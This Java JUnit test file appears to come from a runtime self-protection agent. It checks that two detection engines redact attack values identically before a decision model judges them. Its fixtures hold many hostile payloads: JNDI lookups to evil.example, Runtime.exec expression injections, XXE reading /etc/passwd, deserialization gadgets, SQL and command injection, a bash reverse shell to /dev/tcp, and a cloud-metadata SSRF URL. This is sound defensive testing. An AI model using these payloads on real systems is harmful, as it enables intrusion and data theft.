package io.ohmyrasp.agent.backport;

import static org.junit.jupiter.api.Assertions.assertAll;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import io.ohmyrasp.agent.hook.FakeDecisionBroker;
import io.ohmyrasp.agent.hook.OhMyRaspHooks;
import io.ohmyrasp.agent.runtime.AgentRuntime;
import io.ohmyrasp.agent.semantic.SemanticConfig;
import io.ohmyrasp.agent.semantic.SemanticDecisionEngine;
import java.net.URI;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.attribute.PosixFilePermissions;
import java.util.Collections;
import java.util.Enumeration;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.stream.Stream;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.function.Executable;
import org.junit.jupiter.api.io.TempDir;

/**
 * One request, run through the JDK 21/25 engine and through the one of JDK 8/11/17: the decision model is told the same
 * of it and of the finding.
 */
final class DecisionInputParityTest {
  private static final String JNDI = "${jndi:ldap://evil.example/a}";
  private static final String EXEC = "T(java.lang.Runtime).getRuntime().exec('id')";
  /** The application puts the field {@code host} into a shell command. */
  private static final String[] PING = {"sh", "-c", "echo 127.0.0.1; id"};
  private static final BackportLine LINE = new BackportLine("17") {
    @Override public RuntimeException block(String message) { return new IllegalStateException(message); }
    @Override public boolean isBlock(Throwable thrown) { return thrown instanceof IllegalStateException; }
  };

  @TempDir Path dir;
  private FakeDecisionBroker broker;

  @BeforeAll
  static void startTheOtherEngine() {
    BackportLine.install(LINE);
    assertTrue(RaspRuntime.start());
  }

  @AfterAll
  static void stopTheOtherEngine() {
    RaspRuntime.stop();
  }

  @BeforeEach
  void askAboutFindings() throws Exception {
    System.setProperty(LINE.logProperty, dir.resolve("events.jsonl").toString());
    System.setProperty("ohmyrasp.block", "true");
    broker = new FakeDecisionBroker();
    broker.probability.set(0.1d);
    AgentRuntime.get().installDecisionModel(new SemanticConfig(true, broker.endpoint(), FakeDecisionBroker.TOKEN, 0.85d,
        0.50d, 1500, false, SemanticConfig.TRIGGER_ADJUDICATE_FINDINGS, true, SemanticConfig.ALL_HOOKS_MASK, null, null));
    Files.writeString(Files.createFile(dir.resolve("decision-broker.json"),
        PosixFilePermissions.asFileAttribute(PosixFilePermissions.fromString("rw-------"))),
        "{\"endpoint\":\"" + broker.endpoint() + "\",\"token\":\"" + FakeDecisionBroker.TOKEN + "\"}");
    Path control = Files.writeString(dir.resolve("control.json"), "{\"mode\":\"block\",\"decision_model\":"
        + "{\"enabled\":true,\"timeout_ms\":1500,\"trigger_mode\":\"adjudicate_findings\"}}");
    RaspRuntime.pollControl(control);
  }

  @AfterEach
  void reset() {
    AgentRuntime.get().installDecisionModel(SemanticConfig.DISABLED);
    RaspRuntime.pollControl(dir.resolve("no-control-file.json"));
    SemanticDecisionEngine.sharedClient().resetCircuitBreaker();
    System.clearProperty(LINE.logProperty);
    System.clearProperty("ohmyrasp.block");
    broker.close();
  }

  /** Each request rule that withholds the value it decided on, and what the value is told as. */
  @Test
  void theRequestIsToldTheSameWithoutTheValueItsRuleDecidedOn() {
    assertAll(Stream.<Executable>of(
        () -> assertWithheld("request_serialized_client_state", "rO0ABXA", get("/faces/login").with("viewState", "rO0ABXA=")),
        () -> assertWithheld("request_java_bean_pollution", "c2}i",
            get("/rasp/test").with("class.module.classLoader.resources.context.parent.pipeline.first.pattern", "%{c2}i")),
        () -> assertWithheld("request_scheduler_shell_job", "touch",
            get("/run").with("glueType", "GLUE_SHELL").with("glueSource", "touch /tmp/x")),
        () -> assertWithheld("request_debug_process_launch", "touch",
            post("/app/rest/debug/processes").with("exePath", "touch /tmp/x")),
        () -> assertWithheld("request_dynamic_script_config", "Runtime", get("/actuator/gateway/routes/r")
            .with("routeConfig", "{\"filters\":[{\"args\":{\"value\":\"#{" + EXEC + "}\"}}]}")),
        () -> assertWithheld("request_template_loader_enable", "loader", post("/solr/demo/config")
            .with("config", "{\"class\":\"solr.VelocityResponseWriter\",\"params.resource.loader.enabled\":\"true\"}")),
        () -> assertWithheld("request_template_parameter", "Execute", get("/api/render")
            .with("templateBody", "<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ex(\"id\")}")),
        () -> assertWithheld("request_template_source", "attacker", get("/rest/tinymce/1/macro/preview")
            .with("template", "https://attacker.example/poc.vm").with("bundle", "attacker")
            .with("macro", "{\"_template\":\"../attacker.vm\"}")),
        () -> assertWithheld("request_expression_header", "Runtime",
            get("/functionRouter").header("spring.cloud.function.routing-expression", EXEC)),
        () -> assertWithheld("request_expression_parameter", "Runtime", get("/index.action")
            .with("x", "@java.lang.Runtime@getRuntime().exec('id')")
            .with("label", "'+#request.get('.KEY_velocity.struts2.context').internalGet('ognl').findValue(#parameters.x,{})+'")),
        () -> assertWithheld("request_expression_parameter_name", "Runtime",
            get("/index.action").with("redirect:${#a=@java.lang.Runtime@getRuntime().exec('id')}", "1")),
        () -> assertWithheld("request_expression_path", "Runtime",
            get("/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/")),
        () -> assertWithheld("request_jndi_lookup", "evil", get("/app/ping").with("q", JNDI).header("x-api-version", JNDI)),
        // The rule reads "url]" as "url", and so does what is withheld.
        () -> assertWithheld("request_jndi_lookup", "evil", get("/h2-console/x")
            .with("driver", "javax.naming.InitialContext").with("url]", "ldap://evil.example/a")),
        () -> assertWithheld("request_xxe_payload", "passwd", get("/solr/demo/select").with("defType", "xmlparser")
            .with("q", "<?xml version=\"1.0\"?><!DOCTYPE m [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><m>&x;</m>")),
        () -> assertWithheld("request_typed_parameter_deserialization", "aced0005", get("/api/jsonws/invoke")
            .with("+defaultData:com.mchange.v2.c3p0.WrapperConnectionPoolDataSource",
                "{\"userOverridesAsString\":\"HexAsciiSerializedMap:aced00057372003d636f6d2e6d6368\"}")),
        () -> assertWithheld("request_typed_payload_deserialization", "JdbcRowSetImpl", get("/api/import").with("data",
            "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://evil/a\",\"autoCommit\":true}")),
        () -> assertWithheld("request_remote_content_stream", "passwd",
            get("/solr/demo/debug/dump").with("stream.url", "file:///etc/passwd")),
        () -> assertWithheld("request_remote_import_script_write", "attacker",
            get("/webtools/control/forgotPassword/viewdatafile").with("DATAFILE_LOCATION", "http://attacker/r.csv")
                .with("DATAFILE_SAVE", "./applications/accounting/webapp/accounting/index.jsp")
                .with("DATAFILE_IS_URL", "true")),
        () -> assertWithheld("request_repository_webroot_write", "wwwroot",
            post("/_snapshot/yz.jsp").with("type", "fs").with("location", "/usr/local/tomcat/webapps/wwwroot/")),
        () -> assertWithheld("request_plot_command_injection", "touch",
            get("/q").with("m", "sum:sys.cpu.nice").with("key", ";system \"touch /tmp/poc\" \"")),
        () -> assertWithheld("request_upload_filename_override", "shell", post("/index.action")
            .with("top.fileFileName", "../shell.jsp").header("content-type", "multipart/form-data; boundary=x")),
        () -> assertWithheld("request_ogc_filter_sql_injection", "SELECT", get("/geoserver/ows").with("request", "GetFeature")
            .with("CQL_FILTER", "strStartsWith(name,'x'') = true and 1=(SELECT CAST ((SELECT version()) AS integer)) -- ') = true"))));
  }

  /** A known default credential is reported and never stopped, so there is no block to ask the model about. */
  @Test
  void neitherEngineTellsTheModelOfADefaultCredential() {
    Request login = post("/console/j_security_check").with("j_username", "weblogic").with("j_password", "Oracle@123");
    assertEquals("", onPrimary(login));
    assertEquals("", onBackport(login));
  }

  @Test
  void severalValuesOfAParameterAreToldTheSame() {
    String named = assertSameRequest("request_debug_process_launch",
        post("/app/rest/debug/processes").with("exePath", "touch /tmp/x", "", "touch /tmp/y"));
    assertTrue(named.contains("\"exePath\":\"[redacted]\""), named);

    String read = assertSameRequest("request_jndi_lookup", get("/app/ping").with("q", JNDI, "", "plain", JNDI));
    assertTrue(read.contains("\"q\":\"[redacted],,plain,[redacted]\""), read);
  }

  @Test
  void aRequestThatGoesOnWithARejectedTokenIsToldTheSame() {
    Request request = get("/de2api/user/info").header("x-de-token", "eyJhbGciOiJIUzI1NiJ9.eyJ1aWQiOjF9.c2lnbmF0dXJl");
    OhMyRaspHooks.beforeDataEaseFilterContinuation("token rejected", request);
    String primary = broker.evaluated.getAndSet("");
    BackportHooks.beforeHttpRequest(request);
    try {
      BackportHooks.beforeDataEaseFilterContinuation("token rejected", request);
    } finally {
      BackportHooks.afterHttpRequest();
    }
    assertTrue(primary.contains("request_jwt_verification_failure"), primary);
    assertEquals(requestOf(primary), requestOf(broker.evaluated.get()));
  }

  @Test
  void aSinksFindingIsToldTheSame() {
    String several = assertSameRequest("command", get("/app/ping").with("host", "10.0.0.1", "127.0.0.1; id"), PING);
    assertTrue(several.contains("\"parameters\":{\"page\":\"2\",\"host\":\"10.0.0.1,127.0.0.1; id\"}"), several);

    for (String field : List.of("host", "cmd", "password")) {
      Request form = form("/app/ping").with("note", "hunter2-Secret").with(field, "127.0.0.1; id");
      String told = assertSameRequest("command", form, PING);
      assertTrue(told.contains("\"parameters\":{}"), told);
      String primary = input(onPrimary(form, PING));
      assertEquals(primary, input(onBackport(form, PING)));
      assertEquals("input_field=" + field + ", input_value=" + ("password".equals(field) ? "[redacted]" : "127.0.0.1; id")
          + ", operand=command, 24 chars", primary);
    }
  }

  /** The application may hold a field the agent has not seen: the command is withheld, and no field is named. */
  @Test
  void aSinksFindingOnAFormNobodyAskedForIsToldTheSame() {
    String[] shell = {"bash", "-c", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"};
    Request form = form("/app/ping").unread().with("note", "hunter2-Secret").with("host", shell[2]);
    String told = assertSameRequest("command", form, shell);
    assertTrue(told.contains("\"parameters\":{}"), told);
    for (String all : List.of(onPrimary(form, shell), onBackport(form, shell))) {
      assertTrue(input(all).matches("operand=command, \\d+ chars"), all);
      assertFalse(all.contains("/dev/tcp") || all.contains("hunter2"), all);
    }
  }

  /** The other engine is told nothing here (Java8DecisionModelTest); this one keeps the request that started it. */
  @Test
  void anExchangeOfAnEarlierRequestIsToldWithThatRequestOnThePrimary() {
    URI metadata = URI.create("http://169.254.169.254/latest/meta-data/");
    Object carried = new Object();
    enterPrimary(form("/first").with("feed", metadata.toString()));
    OhMyRaspHooks.captureHttpSubmission(carried, metadata);
    OhMyRaspHooks.exitHttpRequest();
    enterPrimary(form("/second").with("other", metadata.toString()));
    OhMyRaspHooks.beforeHttpExchange(carried, new Object(), metadata);
    OhMyRaspHooks.exitHttpRequest();
    String told = broker.evaluated.get();
    assertTrue(told.contains("\"uri\":\"/first\"") && told.contains("input_field=feed"), told);
    assertFalse(told.contains("other") || told.contains("/second"), told);
  }

  private void assertWithheld(String family, String secret, Request request) {
    String told = assertSameRequest(family, request);
    assertTrue(told.contains("[redacted]"), told);
    assertFalse(told.contains(secret), told);
  }

  /** What both engines tell of the request, once each has found {@code family} on it. */
  private String assertSameRequest(String family, Request request, String... command) {
    String primary = onPrimary(request, command);
    String backport = onBackport(request, command);
    assertTrue(primary.contains("\"algorithm\":\"" + family), family + " on the primary: " + primary);
    assertTrue(backport.contains("\"algorithm\":\"java17_" + family), family + " on the backport: " + backport);
    assertEquals(requestOf(primary), requestOf(backport), family);
    return requestOf(primary);
  }

  private static String requestOf(String told) {
    return told.substring(told.indexOf("\"request\":{"), told.indexOf(",\"call_stack\""));
  }

  /** The input a finding names, and its operand: the rest of its details are each engine's rule's. */
  private static String input(String told) {
    return told.replaceFirst("(?s).*?((input_field=[^}]*)?operand=[^}]*?chars).*", "$1");
  }

  /** The request enters, and the application asks for the fields of its form. */
  private static void enterPrimary(Request request) {
    OhMyRaspHooks.enterHttpRequest(request, null);
    if (request.asked()) {
      Object token = OhMyRaspHooks.beforeParameterAccess(request);
      request.getParameterMap();
      OhMyRaspHooks.afterParameterAccess(token);
    }
  }

  private String onPrimary(Request request, String... command) {
    broker.evaluated.set("");
    enterPrimary(request);
    try {
      if (command.length > 0) OhMyRaspHooks.beforeProcessBuilderStart(new ProcessBuilder(command));
    } finally {
      OhMyRaspHooks.exitHttpRequest();
    }
    return broker.evaluated.get();
  }

  private String onBackport(Request request, String... command) {
    broker.evaluated.set("");
    BackportHooks.beforeHttpRequest(request);
    try {
      if (request.asked()) {
        Object token = BackportHooks.beforeParameterAccess(request);
        request.getParameterMap();
        BackportHooks.afterParameterAccess(token);
      }
      if (command.length > 0) BackportHooks.beforeProcessBuilderStart(new ProcessBuilder(command));
    } finally {
      BackportHooks.afterHttpRequest();
    }
    return broker.evaluated.get();
  }

  private static Request get(String uri) {
    return new Request("GET", uri, false).with("page", "2");
  }

  /** A POST with its parameters in the query string, and no body. */
  private static Request post(String uri) {
    return new Request("POST", uri, false).with("page", "2");
  }

  private static Request form(String uri) {
    return new Request("POST", uri, true).header("content-type", "application/x-www-form-urlencoded");
  }

  /** A servlet request, whose parameters are its query string's or a form's. */
  public static final class Request {
    private final String method;
    private final String uri;
    private final boolean form;
    private final Map<String, String[]> parameters = new LinkedHashMap<>();
    private final Map<String, String> headers = new LinkedHashMap<>();
    private String query = "";
    private boolean unread;

    Request(String method, String uri, boolean form) {
      this.method = method;
      this.uri = uri;
      this.form = form;
    }

    Request with(String name, String... values) {
      parameters.put(name, values);
      for (String value : values) {
        if (!form) query += (query.isEmpty() ? "" : "&") + encoded(name) + "=" + encoded(value);
      }
      return this;
    }

    Request header(String name, String value) {
      headers.put(name, value);
      return this;
    }

    /** A form whose fields the application has not asked for. */
    Request unread() {
      unread = true;
      return this;
    }

    boolean asked() { return form && !unread; }

    private static String encoded(String text) {
      return URLEncoder.encode(text, StandardCharsets.UTF_8);
    }

    public String getMethod() { return method; }
    public String getRequestURI() { return uri; }
    public String getQueryString() { return query; }
    public Map<String, String[]> getParameterMap() { return parameters; }
    public Enumeration<String> getHeaderNames() { return Collections.enumeration(headers.keySet()); }
    public String getHeader(String name) { return headers.get(name.toLowerCase(java.util.Locale.ROOT)); }
    public String getContentType() { return getHeader("content-type"); }
    public long getContentLengthLong() { return form ? 40 : -1; }
  }
}
